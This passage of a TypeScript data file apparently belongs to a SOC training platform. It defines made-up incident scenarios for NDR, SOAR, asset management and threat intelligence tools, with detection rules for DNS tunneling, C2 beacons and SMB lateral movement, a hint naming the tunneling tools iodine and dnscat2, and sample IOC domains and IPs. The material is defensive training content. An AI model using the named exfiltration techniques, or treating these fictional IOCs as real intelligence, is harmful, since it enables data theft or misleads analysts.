        { time: '11:05:00', event: '250+ unique subdomain queries in 5 minutes — encoding pattern detected', source: 'NDR Anomaly Detection' },
        { time: '11:06:00', event: 'Decoded payload contains: employee names, email addresses, salary data', source: 'NDR Deep Inspection' },
        { time: '11:07:00', event: 'Cross-reference: WORKSTATION-089 user accessed HR share 30 min prior', source: 'SIEM Correlation' }
      ],
      investigationSteps: [
        { step: 1, action: 'Analyze DNS query patterns', tool: 'NDR DNS Dashboard', expected: 'Long subdomain names with Base64-like characters = DNS tunneling', hint: 'Normal DNS queries are short; tunneling queries are 50+ characters' },
        { step: 2, action: 'Decode the data being exfiltrated', tool: 'NDR Packet Capture', expected: 'Base64 decode reveals structured PII data', hint: 'Use CyberChef to decode Base64 subdomains' },
        { step: 3, action: 'Identify the exfiltration tool', tool: 'EDR + NDR', expected: 'Check what process is generating DNS queries on endpoint', hint: 'Could be iodine, dnscat2, or custom tool' },
        { step: 4, action: 'Assess data scope', tool: 'SIEM + File Audit', expected: 'Correlate with file access logs to determine what was stolen', hint: 'Check HR share access logs for the user' },
        { step: 5, action: 'Contain the exfiltration channel', tool: 'DNS + Firewall', expected: 'Sinkhole the domain, block at DNS resolver, isolate endpoint', hint: 'Block the domain at internal DNS — not just firewall' }
      ],
      iocs: [
        { type: 'Domain', value: 'data-sync-service.xyz', context: 'DNS tunneling C2/exfiltration domain' },
        { type: 'Pattern', value: 'Base64-encoded DNS subdomains > 50 chars', context: 'DNS tunneling indicator' },
        { type: 'Volume', value: '250+ unique DNS queries in 5 min', context: 'Abnormal DNS query volume' },
        { type: 'Data', value: 'Employee PII (names, emails, salary)', context: 'Exfiltrated sensitive data' }
      ],
      correctAction: 'Sinkhole domain at internal DNS resolvers, block at firewall, isolate WORKSTATION-089, identify exfiltration tool, assess total data loss, engage Legal for DPDP notification, file CERT-In report.',
      wrongActions: [
        'Only blocking the domain without isolating the endpoint',
        'Not decoding the DNS queries to assess data loss scope',
        'Ignoring the file access correlation (missing the full picture)',
        'Not checking other endpoints for similar DNS patterns'
      ],
      businessImpact: 'Employee PII (salary, personal data) exfiltrated via DNS. DPDP Act notification required. DNS tunneling bypassed all firewall rules — indicates gap in egress controls.',
      frameworks: ['NIST CSF DE.CM-1', 'ISO 27001 A.13.1.1', 'MITRE ATT&CK T1048.003', 'CERT-In Reporting'],
      certAlignment: ['CompTIA Security+ Domain 3', 'CEH Module 12', 'CySA+ Domain 3']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand network monitoring, protocols, and baseline behavior', tasks: ['Study network protocol analysis fundamentals', 'Learn DNS/HTTP/HTTPS traffic patterns', 'Understand behavioral baselining', 'Review C2 communication patterns'], unlockCriteria: 'Complete reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided network investigation', tasks: ['Analyze pre-loaded DNS tunneling alert', 'Identify C2 beacon patterns in traffic', 'Correlate network and endpoint data', 'Practice traffic replay analysis'], unlockCriteria: 'Complete guided investigation' },
    { level: 'practise', label: 'PRACTISE', description: 'Investigate network anomalies independently', tasks: ['Detect lateral movement via SMB analysis', 'Identify encrypted C2 via JA3 fingerprinting', 'Analyze traffic spike for exfiltration', 'Write network detection signature'], unlockCriteria: 'Detect 3 network-based threats' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build network detection rules', tasks: ['Create DNS tunneling detection rule', 'Build C2 beacon pattern detector', 'Design network segmentation monitoring', 'Implement traffic baseline thresholds'], unlockCriteria: 'Deploy 1 network detection rule' },
    { level: 'excel', label: 'EXCEL', description: 'Handle encrypted/obfuscated network attacks', tasks: ['Detect C2 over HTTPS using metadata analysis', 'Investigate protocol abuse (DNS over HTTPS)', 'Analyze multi-hop proxy chains', 'Produce network forensic report'], unlockCriteria: 'Score 90%+ on advanced scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['DE.CM-1 (Network Monitoring)', 'DE.AE-1 (Baseline Established)'], relevance: 'NDR is primary network monitoring implementation' },
    { name: 'ISO 27001', controls: ['A.13.1.1 (Network Controls)', 'A.13.1.2 (Network Services)'], relevance: 'Network monitoring is mandatory control' },
    { name: 'MITRE ATT&CK', controls: ['Lateral Movement', 'Command and Control', 'Exfiltration'], relevance: 'NDR detects network-based attack phases' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 3: Security Architecture'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 12: Sniffing'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 3: Security Operations'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│           NETWORK TRAFFIC ANALYSIS                   │
├─────────────────────────────────────────────────────┤
│                                                      │
│  [Internet] ←──→ [Firewall] ←──→ [DMZ]             │
│                      │                               │
│                 [NDR Sensor]                          │
│                      │                               │
│            ┌─────────┴─────────┐                     │
│            │   Core Switch     │                     │
│            │   [SPAN Port]     │                     │
│            └─┬───┬───┬───┬────┘                     │
│              │   │   │   │                           │
│           Servers Users  IoT  Cloud                   │
│                                                      │
│  Traffic Baseline:                                   │
│  ━━━━━━━━━━━━━━━━━━━━━  Normal (80%)                │
│  ▓▓▓▓▓▓▓▓             Anomalous (15%)               │
│  ████                  Malicious (5%)                │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Traffic Analyzed', value: '12.4 Gbps', target: '< 20 Gbps', status: 'good' },
    { name: 'Anomalies Detected', value: '34', target: 'N/A', status: 'warning' },
    { name: 'C2 Candidates', value: '2', target: '0', status: 'critical' },
    { name: 'Lateral Movement Alerts', value: '5', target: '< 3', status: 'warning' },
    { name: 'DNS Queries/sec', value: '2,100', target: '< 5,000', status: 'good' },
    { name: 'Encrypted Traffic', value: '78%', target: 'N/A', status: 'good' }
  ],
  correlationRules: [
    { name: 'DNS Tunneling', logic: 'IF dns_query_length > 50 AND unique_subdomains > 100 WITHIN 5min THEN alert CRITICAL', severity: 'critical' },
    { name: 'C2 Beacon', logic: 'IF outbound_interval_consistent AND dest_new_domain AND volume_low THEN alert HIGH', severity: 'high' },
    { name: 'SMB Lateral Movement', logic: 'IF SMB connections to 3+ unique hosts WITHIN 10min THEN alert CRITICAL', severity: 'critical' }
  ]
};

// ============================================================================
// SOAR CONTENT
// ============================================================================
const soarContent: SOCToolContent = {
  toolId: 'soar',
  fiveW1H: {
    what: 'Security Orchestration, Automation, and Response — platform that automates repetitive SOC workflows, orchestrates multi-tool responses, and manages incident cases from detection to resolution. Connects SIEM, EDR, NDR, firewall, email gateway, and ticketing systems into unified playbooks.',
    why: 'A SOC analyst manually triaging an alert takes 15-30 minutes: check SIEM → check EDR → check threat intel → check IAM → decide → contain → document. SOAR automates the first 5 steps in seconds, reducing MTTR by 70%. At 500+ alerts/day, manual triage is impossible. SOAR ensures consistency — every alert follows the same process.',
    who: 'SOC L1: Execute automated playbooks, handle escalated exceptions. SOC L2: Design and tune playbooks, create new automation workflows. SOC Manager: Monitor automation metrics, approve playbook changes. Security Engineer: API integrations, custom actions.',
    when: 'Automated: SIEM offense → SOAR playbook triggers within 30 seconds. Semi-automated: Playbook enriches, presents decision to analyst, waits for input. Scheduled: Daily/weekly automated reports, IOC sweeps, compliance checks. On-demand: Manual playbook execution for ad-hoc tasks.',
    where: 'Cloud-hosted or on-premises. Integrates with: SIEM (offense ingestion), EDR (containment actions), Firewall (block rules), Email Gateway (quarantine), IAM (account disable), Ticketing (case creation), Threat Intel (IOC enrichment).',
    how: 'Trigger (SIEM offense / manual) → Playbook Selection → Automated Enrichment (threat intel, asset context, IAM lookup) → Decision Point (auto-resolve or analyst input) → Response Action (contain, block, isolate) → Documentation (case notes, timeline) → Metrics Update → Close or Escalate.'
  },
  incidents: [
    {
      id: 'SOAR-INC-001',
      title: 'Automated Phishing Response Playbook Execution',
      severity: 'high',
      category: 'Phishing Response',
      mitreTactic: 'Initial Access',
      mitreId: 'T1566.001',
      description: 'SOAR playbook automatically triggered when SIEM detected phishing campaign. Demonstrates automated enrichment, containment, and communication workflow.',
      timeline: [
        { time: '10:00:00', event: 'SIEM offense: Phishing campaign detected (12 emails)', source: 'SIEM → SOAR Trigger' },
        { time: '10:00:05', event: 'SOAR Playbook "Phishing-Response-v3" initiated', source: 'SOAR Engine' },
        { time: '10:00:10', event: 'Auto-enrichment: Sender domain WHOIS (registered 1 day ago)', source: 'SOAR → Threat Intel API' },
        { time: '10:00:15', event: 'Auto-enrichment: URL reputation check (malicious)', source: 'SOAR → VirusTotal API' },
        { time: '10:00:20', event: 'Auto-enrichment: Attachment hash check (known malware)', source: 'SOAR → Malware DB' },
        { time: '10:00:30', event: 'DECISION POINT: Auto-quarantine or escalate to analyst?', source: 'SOAR Decision Node' },
        { time: '10:00:35', event: 'Auto-quarantine: Removed emails from all 12 mailboxes', source: 'SOAR → Email Gateway API' },
        { time: '10:00:40', event: 'Auto-block: Sender domain blocked at email gateway', source: 'SOAR → Email Policy' },
        { time: '10:00:45', event: 'Check: Did any user click the URL? → 1 user clicked', source: 'SOAR → Proxy Logs' },
        { time: '10:01:00', event: 'ESCALATION: User clicked — EDR scan initiated on endpoint', source: 'SOAR → EDR API' },
        { time: '10:01:30', event: 'Case created in ticketing system with full timeline', source: 'SOAR → ServiceNow' }
      ],
      investigationSteps: [
        { step: 1, action: 'Review SOAR playbook execution log', tool: 'SOAR Dashboard', expected: 'Verify all automated steps completed successfully', hint: 'Check for any failed API calls or timeouts' },
        { step: 2, action: 'Validate auto-enrichment results', tool: 'SOAR Enrichment Panel', expected: 'Confirm domain reputation, URL analysis, hash results', hint: 'Cross-reference with manual threat intel check' },
        { step: 3, action: 'Verify email quarantine scope', tool: 'Email Gateway', expected: 'All 12 emails removed from all mailboxes', hint: 'Check for any emails that were already forwarded' },
        { step: 4, action: 'Handle the escalated click case', tool: 'EDR + SOAR', expected: 'Investigate the user who clicked — check for malware execution', hint: 'This is where human judgment is needed — SOAR escalated correctly' },
        { step: 5, action: 'Close the case with documentation', tool: 'SOAR Case Management', expected: 'Complete incident report with timeline, actions, and lessons learned', hint: 'Include metrics: Time to Detect, Time to Contain, Time to Resolve' }
      ],
      iocs: [
        { type: 'Automation', value: 'Playbook executed in 90 seconds', context: 'Manual process would take 25-30 minutes' },
        { type: 'Integration', value: '5 tools orchestrated', context: 'SIEM, Threat Intel, Email, EDR, Ticketing' },
        { type: 'Decision', value: 'Auto-quarantine + escalation for click', context: 'Correct split — routine action automated, exception escalated' }
      ],
      correctAction: 'Review automated actions, handle the escalated user click case manually, verify no other users interacted with the phishing content, update playbook if needed, close case with full documentation.',
      wrongActions: [
        'Overriding SOAR automation without reviewing the results first',
        'Closing the case without investigating the user who clicked',
        'Not checking if the playbook missed any steps',
        'Not updating the playbook with lessons learned'
      ],
      businessImpact: 'Phishing campaign contained in 90 seconds vs 25-30 minutes manually. 11 of 12 users protected before they could interact with malicious content. One user click escalated for investigation.',
      frameworks: ['NIST CSF RS.RP-1', 'ISO 27001 A.16.1.5', 'SOAR Best Practices', 'MITRE ATT&CK T1566.001'],
      certAlignment: ['CompTIA Security+ Domain 4', 'SC-200 Module 4', 'CISSP Domain 7']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand SOAR architecture, playbook design, and API orchestration', tasks: ['Study SOAR workflow concepts', 'Learn playbook trigger types', 'Understand API integration patterns', 'Review common automation use cases'], unlockCriteria: 'Complete reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided playbook execution', tasks: ['Execute pre-built phishing response playbook', 'Review automated enrichment results', 'Handle decision point in guided mode', 'Close case with documentation'], unlockCriteria: 'Complete guided playbook execution' },
    { level: 'practise', label: 'PRACTISE', description: 'Manage SOAR workflows independently', tasks: ['Execute 3 different playbooks for various alert types', 'Handle playbook failures and fallback actions', 'Customize enrichment sources', 'Design case management workflow'], unlockCriteria: 'Successfully execute 3 playbooks' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build custom playbooks', tasks: ['Design new playbook for insider threat detection', 'Create multi-tool orchestration workflow', 'Build automated compliance reporting playbook', 'Implement SLA monitoring automation'], unlockCriteria: 'Deploy 1 custom playbook' },
    { level: 'excel', label: 'EXCEL', description: 'Optimize SOC automation strategy', tasks: ['Handle playbook cascade failures under pressure', 'Design exception handling for edge cases', 'Build metrics dashboard for automation ROI', 'Produce automation strategy for CISO'], unlockCriteria: 'Score 90%+ on automation scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['RS.RP-1 (Response Planning)', 'RS.CO-1 (Response Communications)'], relevance: 'SOAR automates response planning and execution' },
    { name: 'ISO 27001', controls: ['A.16.1.5 (Response to Incidents)', 'A.16.1.6 (Learning from Incidents)'], relevance: 'Playbooks implement standardized incident response' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 4: Security Operations'] },
    { name: 'SC-200', examCode: 'Microsoft Security Operations', domains: ['Module 4: Microsoft Sentinel SOAR'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 7: Security Operations'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│              SOAR PLAYBOOK FLOW                      │
├─────────────────────────────────────────────────────┤
│                                                      │
│  [SIEM Offense] ──→ [TRIGGER]                       │
│                        │                             │
│                   ┌────▼────┐                        │
│                   │ ENRICH  │ ← Threat Intel API     │
│                   │         │ ← Asset Context         │
│                   │         │ ← IAM Lookup            │
│                   └────┬────┘                        │
│                        │                             │
│                   ┌────▼────┐                        │
│                   │ DECIDE  │ Auto or Analyst?        │
│                   └──┬───┬──┘                        │
│                 Auto │   │ Escalate                   │
│               ┌──────▼┐ ┌▼───────┐                   │
│               │CONTAIN│ │ANALYST │                   │
│               │ Block │ │ Review │                   │
│               │Isolate│ │ Decide │                   │
│               └──┬────┘ └───┬────┘                   │
│                  │          │                         │
│               ┌──▼──────────▼──┐                     │
│               │   DOCUMENT     │                     │
│               │ Case + Metrics │                     │
│               └────────────────┘                     │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Playbooks Active', value: '24', target: 'N/A', status: 'good' },
    { name: 'Auto-Resolved', value: '67%', target: '> 60%', status: 'good' },
    { name: 'Avg Playbook Time', value: '42s', target: '< 60s', status: 'good' },
    { name: 'Failed Executions', value: '3', target: '0', status: 'warning' },
    { name: 'API Health', value: '98.7%', target: '> 99%', status: 'warning' },
    { name: 'MTTR Improvement', value: '73%', target: '> 50%', status: 'good' }
  ],
  correlationRules: [
    { name: 'Playbook Trigger', logic: 'IF siem_offense AND severity >= HIGH THEN execute playbook_auto', severity: 'high' },
    { name: 'Escalation Rule', logic: 'IF enrichment_score >= 80 OR user_clicked THEN escalate_to_analyst', severity: 'high' },
    { name: 'Auto-Resolve', logic: 'IF known_false_positive AND enrichment_clean THEN auto_close', severity: 'low' }
  ]
};

// ============================================================================
// REMAINING TOOLS (Asset Mgmt, Threat Intel, GRC)
// ============================================================================
const assetContent: SOCToolContent = {
  toolId: 'asset_mgmt',
  fiveW1H: {
    what: 'Asset and Risk Management — centralized inventory of all hardware, software, users, and data assets across the enterprise with criticality scoring, vulnerability mapping, and business impact classification. The foundation of every security decision.',
    why: 'You cannot protect what you do not know exists. When a SIEM alert fires on IP 10.10.5.42, you need to know: Is this a Domain Controller or a test VM? Who owns it? What data does it hold? What business process depends on it? Asset management answers these questions in seconds, enabling risk-based triage.',
    who: 'SOC Analyst: Context for alert triage (asset criticality determines priority). IT Operations: Asset lifecycle management. Risk Manager: Risk assessment based on asset value. Compliance Officer: Audit scope and evidence.',
    when: 'Continuous: Auto-discovery scans every 4 hours. Real-time: Asset context enrichment during alert triage. Scheduled: Monthly vulnerability scans, quarterly risk assessments. Triggered: New asset onboarding, decommissioning.',
    where: 'CMDB (Configuration Management Database) integrated with: SIEM (asset enrichment), EDR (agent deployment tracking), Vulnerability Scanner (scan results), IAM (user-to-device mapping), Network (DHCP/DNS discovery).',
    how: 'Auto-Discovery (network scan) → Classification (server/workstation/IoT) → Criticality Scoring (BIA) → Vulnerability Mapping → Risk Score Calculation → Owner Assignment → Lifecycle Tracking → Compliance Evidence.'
  },
  incidents: [
    {
      id: 'ASSET-INC-001',
      title: 'Unmanaged IoT Device Bridging Air-Gapped Network',
      severity: 'critical' as const,
      category: 'Shadow IT → Network Exposure',
      mitreTactic: 'Initial Access',
      mitreId: 'T1200',
      description: 'Network scan discovered an unmanaged Raspberry Pi on the OT/SCADA VLAN bridging to the corporate Wi-Fi. Device has no EDR agent, no asset record, and is running an SSH tunnel to an external IP. The air-gap between OT and IT networks has been compromised.',
      timeline: [
        { time: '06:15', event: 'Automated asset discovery scan detects unknown MAC address on OT VLAN', source: 'CMDB Scanner' },
        { time: '06:18', event: 'Device identified as Raspberry Pi (vendor OUI match)', source: 'Network Discovery' },
        { time: '06:22', event: 'Port scan shows SSH (22), HTTP (8080) open', source: 'Vulnerability Scanner' },
        { time: '06:30', event: 'Firewall logs show outbound SSH tunnel to 91.234.56.78', source: 'Firewall' },
        { time: '06:45', event: 'Cross-reference: Device also connected to Corp-WiFi SSID', source: 'Wireless Controller' },
        { time: '07:00', event: 'No asset record found in CMDB — classified as Shadow IT', source: 'CMDB' }
      ],
      investigationSteps: [
        { step: 1, action: 'Identify the unknown device in asset inventory', tool: 'CMDB/Asset Manager', expected: 'No record found — confirm shadow IT classification', hint: 'Search by MAC address and IP, check DHCP lease history' },
        { step: 2, action: 'Determine network position and connections', tool: 'Network Topology Map', expected: 'Device bridges OT VLAN and Corporate Wi-Fi', hint: 'Check which switch port and VLAN the device is on' },
        { step: 3, action: 'Assess business impact of air-gap breach', tool: 'Risk Assessment', expected: 'Critical — OT/SCADA exposure to corporate network', hint: 'OT systems control physical processes — any bridge is critical' },
        { step: 4, action: 'Recommend immediate containment', tool: 'Incident Response', expected: 'Port shutdown, device isolation, forensic imaging', hint: 'Disable the switch port first, then physically retrieve the device' }
      ],
      iocs: [
        { type: 'MAC', value: 'B8:27:EB:XX:XX:XX', context: 'Raspberry Pi Foundation OUI — consumer hardware on enterprise OT network' },
        { type: 'IP', value: '91.234.56.78', context: 'External SSH tunnel destination — hosting provider in Eastern Europe' },
        { type: 'Service', value: 'SSH tunnel on port 22', context: 'Persistent reverse tunnel bypassing firewall controls' }
      ],
      correctAction: 'Immediately disable switch port to isolate device. Alert SOC and OT security team. Create emergency change ticket. Forensically image device. Trace who connected it and why. Review all OT VLAN traffic for the device active period. Update asset discovery policies to alert on new OT VLAN devices within 5 minutes.',
      wrongActions: [
        'Ignoring the device because it is "just a Raspberry Pi"',
        'Waiting until next scheduled scan to investigate',
        'Only blocking the external IP without isolating the device',
        'Not notifying the OT security team about the air-gap breach'
      ],
      businessImpact: 'Air-gap breach between IT and OT networks. SCADA systems controlling physical processes (power, manufacturing, water treatment) are now reachable from corporate network. Potential for catastrophic physical damage, regulatory violation (IEC 62443), and insurance invalidation. Estimated impact: $2-50M depending on OT environment.',
      frameworks: ['NIST CSF ID.AM-1', 'CIS Control 1', 'IEC 62443', 'ISO 27001 A.8.1.1'],
      certAlignment: ['CompTIA Security+', 'CISSP Domain 2']
    },
    {
      id: 'ASSET-INC-002',
      title: 'Decommissioned Server Still Active with Critical Vulnerabilities',
      severity: 'high' as const,
      category: 'Asset Lifecycle Failure',
      mitreTactic: 'Exploitation',
      mitreId: 'T1190',
      description: 'Vulnerability scan found a server marked as "decommissioned" in CMDB still running with 3 critical CVEs (including Log4Shell). Server hosts legacy application with database containing 15,000 customer records. Last patched 18 months ago.',
      timeline: [
        { time: '09:00', event: 'Quarterly vulnerability scan initiated', source: 'Vulnerability Scanner' },
        { time: '09:45', event: 'Server APP-LEGACY-03 flagged: 3 critical, 7 high CVEs', source: 'Vulnerability Scanner' },
        { time: '09:50', event: 'CMDB lookup shows server status: "Decommissioned" since 6 months ago', source: 'CMDB' },
        { time: '10:00', event: 'Network scan confirms server is live, responding on ports 80, 443, 3306', source: 'Network Scanner' },
        { time: '10:15', event: 'Database contains PII: 15,000 customer records with Aadhaar numbers', source: 'Data Classification' }
      ],
      investigationSteps: [
        { step: 1, action: 'Verify asset status in CMDB vs reality', tool: 'CMDB', expected: 'Status mismatch: CMDB says decommissioned, but server is live', hint: 'Compare CMDB status with network scan results' },
        { step: 2, action: 'Assess vulnerability exposure', tool: 'Vulnerability Scanner', expected: 'Log4Shell (CVE-2021-44228) + 2 other critical CVEs unpatched', hint: 'Check CVE dates — some are over 2 years old' },
        { step: 3, action: 'Determine data exposure risk', tool: 'Data Classification', expected: '15,000 records with Aadhaar — DPDP Act applicability', hint: 'Aadhaar numbers are sensitive personal data under DPDP Act' },
        { step: 4, action: 'Create remediation plan with timeline', tool: 'Risk Assessment', expected: 'Emergency patch or immediate decommission with data migration', hint: 'Consider both technical fix and compliance notification requirements' }
      ],
      iocs: [
        { type: 'CVE', value: 'CVE-2021-44228', context: 'Log4Shell — CVSS 10.0, actively exploited in the wild' },
        { type: 'Asset', value: 'APP-LEGACY-03', context: 'Marked decommissioned but still active — asset lifecycle failure' },
        { type: 'Data', value: '15,000 Aadhaar records', context: 'Sensitive personal data on unpatched, unmanaged server' }
      ],
      correctAction: 'Immediately isolate server from network (firewall rule). Assess if exploitation has already occurred (check logs). If data breach suspected, start DPDP 72-hour and CERT-In 6-hour notification timers. Plan emergency data migration and proper decommissioning. Update CMDB process to include automated validation.',
      wrongActions: [
        'Simply updating CMDB status without checking if server is actually off',
        'Scheduling patching for next maintenance window (too slow for critical CVEs)',
        'Only blocking external access without checking for internal lateral movement',
        'Not checking if the server has already been compromised'
      ],
      businessImpact: 'Unpatched server with critical CVEs holding 15,000 PII records. If exploited: mandatory DPDP Act notification (72h), CERT-In reporting (6h), potential fine up to ₹250 Crore. Reputational damage from customer data breach. Insurance coverage may be denied due to known unpatched vulnerabilities.',
      frameworks: ['NIST CSF ID.AM-2', 'DPDP Act Section 8', 'CERT-In Guidelines', 'ISO 27001 A.12.6.1'],
      certAlignment: ['CISSP Domain 2', 'CompTIA Security+', 'CySA+']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand asset classification and criticality scoring', tasks: ['Study CMDB structure and asset types', 'Learn BIA (Business Impact Analysis)', 'Understand vulnerability-to-asset mapping', 'Review asset lifecycle management'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Navigate asset inventory and add context to alerts', tasks: ['Look up assets by IP during alert triage', 'Review asset criticality scores', 'Check vulnerability status of affected assets', 'Map asset to business process'], unlockCriteria: 'Complete guided tasks' },
    { level: 'practise', label: 'PRACTISE', description: 'Perform asset-based risk assessment', tasks: ['Calculate risk scores for asset groups', 'Prioritize patching based on asset criticality', 'Create asset change management report', 'Audit asset inventory accuracy'], unlockCriteria: 'Complete 3 risk assessments' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Design asset management workflows', tasks: ['Create auto-discovery configuration', 'Build criticality scoring model', 'Design decommissioning workflow', 'Implement asset-to-SIEM enrichment'], unlockCriteria: 'Deploy 1 workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic asset risk management', tasks: ['Present risk posture to executive leadership', 'Design asset risk reduction roadmap', 'Optimize vulnerability management program', 'Produce compliance evidence package'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['ID.AM-1 (Physical Devices)', 'ID.AM-2 (Software Platforms)', 'ID.AM-5 (Resources Prioritized)'], relevance: 'Asset inventory is the foundation of the Identify function' },
    { name: 'ISO 27001', controls: ['A.8.1.1 (Asset Inventory)', 'A.8.1.2 (Asset Ownership)'], relevance: 'Mandatory control for information asset management' },
    { name: 'CIS Controls', controls: ['Control 1 (Hardware Inventory)', 'Control 2 (Software Inventory)'], relevance: 'First two CIS controls — foundational' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 1: General Security Concepts'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 2: Asset Security'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│              ASSET INVENTORY                         │
├────────────┬──────────┬──────────┬───────────────────┤
│ Asset      │ Type     │Critical  │ Vuln Status       │
├────────────┼──────────┼──────────┼───────────────────┤
│ DC01       │ Server   │ ★★★★★   │ 2 Critical        │
│ DC02       │ Server   │ ★★★★★   │ 1 High            │
│ WEB01      │ Server   │ ★★★★    │ 5 Medium          │
│ DB01       │ Database │ ★★★★★   │ 0 (Patched)       │
│ FW-EDGE-01 │ Firewall │ ★★★★★   │ 1 Critical        │
│ WKS-*      │ Desktop  │ ★★      │ 47 Mixed          │
│ PRINTER-*  │ IoT      │ ★       │ Not Scanned       │
├────────────┴──────────┴──────────┴───────────────────┤
│ Total: 2,547 assets | 47 critical | 12 unmanaged    │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Total Assets', value: '2,547', target: 'N/A', status: 'good' },
    { name: 'Agent Coverage', value: '97%', target: '> 99%', status: 'warning' },
    { name: 'Critical Assets', value: '47', target: 'N/A', status: 'good' },
    { name: 'Unmanaged Assets', value: '12', target: '0', status: 'critical' },
    { name: 'Avg Vuln Age', value: '18 days', target: '< 30 days', status: 'good' },
    { name: 'Patch Compliance', value: '89%', target: '> 95%', status: 'warning' }
  ],
  correlationRules: []
};

const threatIntelContent: SOCToolContent = {
  toolId: 'threat_intel',
  fiveW1H: {
    what: 'Threat Intelligence Platform — aggregates, normalizes, and distributes Indicators of Compromise (IOCs), threat actor profiles, TTPs (Tactics, Techniques, Procedures), and vulnerability intelligence from multiple feeds. Enriches SOC alerts with contextual threat data.',
    why: 'An IP address alone means nothing. Is it a Tor exit node? Is it associated with APT28? Was it used in a campaign targeting financial services last week? Threat intelligence transforms raw data into actionable context. It reduces false positive rates by 30-40% and enables proactive threat hunting.',
    who: 'SOC L1: IOC lookup during alert triage. SOC L2: Threat actor profiling, TTP analysis. Threat Hunter: Proactive hunting based on intelligence reports. CTI Analyst: Feed management, report creation.',
    when: 'Real-time: Automatic alert enrichment via SIEM/SOAR integration. Daily: Feed ingestion and IOC database updates. Weekly: Threat landscape briefings. Ad-hoc: Manual IOC lookups during investigations.',
    where: 'Centralized TIP (Threat Intelligence Platform) with feeds from: Open-source (OTX, Abuse.ch, MISP), Commercial (CrowdStrike, Recorded Future), Government (CERT-In advisories, CISA), Internal (past incident IOCs).',
    how: 'Feed Ingestion → Normalization (STIX/TAXII) → Deduplication → Scoring → Distribution to SIEM/EDR/Firewall → Alert Enrichment → Analyst Context → Threat Hunting Queries → Reporting.'
  },
  incidents: [
    {
      id: 'TI-INC-001',
      title: 'APT Group Targeting Financial Sector — IOC Match in Environment',
      severity: 'critical' as const,
      category: 'Threat Actor Campaign',
      mitreTactic: 'Command and Control',
      mitreId: 'T1071.001',
      description: 'Threat intelligence feed reports active APT campaign (Lazarus Group) targeting Indian financial services. IOC cross-reference reveals 3 matching domains in your DNS logs from the past 72 hours. Two endpoints have communicated with known C2 infrastructure.',
      timeline: [
        { time: '08:00', event: 'CERT-In advisory: APT targeting Indian fintech with spear-phishing', source: 'CERT-In Feed' },
        { time: '08:15', event: 'TIP ingests 47 new IOCs (domains, IPs, hashes) from advisory', source: 'Threat Intel Platform' },
        { time: '08:20', event: 'Automated IOC scan: 3 domain matches in DNS logs (past 72h)', source: 'SIEM Enrichment' },
        { time: '08:25', event: 'Two endpoints (WKS-042, WKS-089) resolved malicious domains', source: 'DNS Logs' },
        { time: '08:30', event: 'EDR shows suspicious PowerShell activity on WKS-042', source: 'EDR' },
        { time: '08:35', event: 'Hash match: payload.dll on WKS-042 matches APT toolkit hash', source: 'TIP' }
      ],
      investigationSteps: [
        { step: 1, action: 'Ingest and validate threat intelligence IOCs', tool: 'Threat Intel Platform', expected: '47 IOCs ingested, 3 domain matches found in environment', hint: 'Cross-reference IOCs against DNS, proxy, and firewall logs for the past 7 days' },
        { step: 2, action: 'Identify affected endpoints and scope of compromise', tool: 'SIEM + EDR', expected: 'WKS-042 confirmed compromised, WKS-089 needs investigation', hint: 'Check process trees and network connections on both endpoints' },
        { step: 3, action: 'Profile the threat actor and expected TTPs', tool: 'TIP Actor Profiles', expected: 'Lazarus Group — financial motivation, targets banking/fintech, uses custom RATs', hint: 'Review MITRE ATT&CK page for Lazarus Group known techniques' },
        { step: 4, action: 'Create detection rules for remaining IOCs', tool: 'SIEM Rule Builder', expected: 'Block rules for all 47 IOCs, hunting queries for related TTPs', hint: 'Deploy IOCs to firewall, proxy, and EDR blocklists simultaneously' }
      ],
      iocs: [
        { type: 'Domain', value: 'update-service-cdn.xyz', context: 'C2 domain — registered 5 days ago, Lazarus campaign infrastructure' },
        { type: 'Domain', value: 'secure-banking-portal.com', context: 'Phishing domain mimicking banking portal' },
        { type: 'Hash', value: 'a1b2c3d4e5f6...', context: 'Custom RAT payload — matches Lazarus toolkit' },
        { type: 'IP', value: '185.141.63.0/24', context: 'C2 infrastructure subnet — bulletproof hosting provider' }
      ],
      correctAction: 'Isolate confirmed compromised endpoints immediately. Block all 47 IOCs across firewall, proxy, DNS, and EDR. Initiate threat hunt for related TTPs across entire environment. Notify CERT-In within 6 hours as this is a confirmed APT incident. Create SIEM detection rules for Lazarus-specific techniques. Brief executive team on targeted attack.',
      wrongActions: [
        'Only blocking the 3 matched domains without deploying all 47 IOCs',
        'Treating DNS resolution as benign without checking endpoint activity',
        'Not notifying CERT-In because "we contained it internally"',
        'Waiting for more evidence before isolating compromised endpoints'
      ],
      businessImpact: 'APT group with financial motivation actively targeting your organization. If successful: theft of banking credentials, wire fraud, customer data exfiltration. Regulatory: mandatory CERT-In 6-hour reporting for APT incidents. Potential financial loss: ₹10-100 Crore. Sector-wide implications if attack infrastructure is shared.',
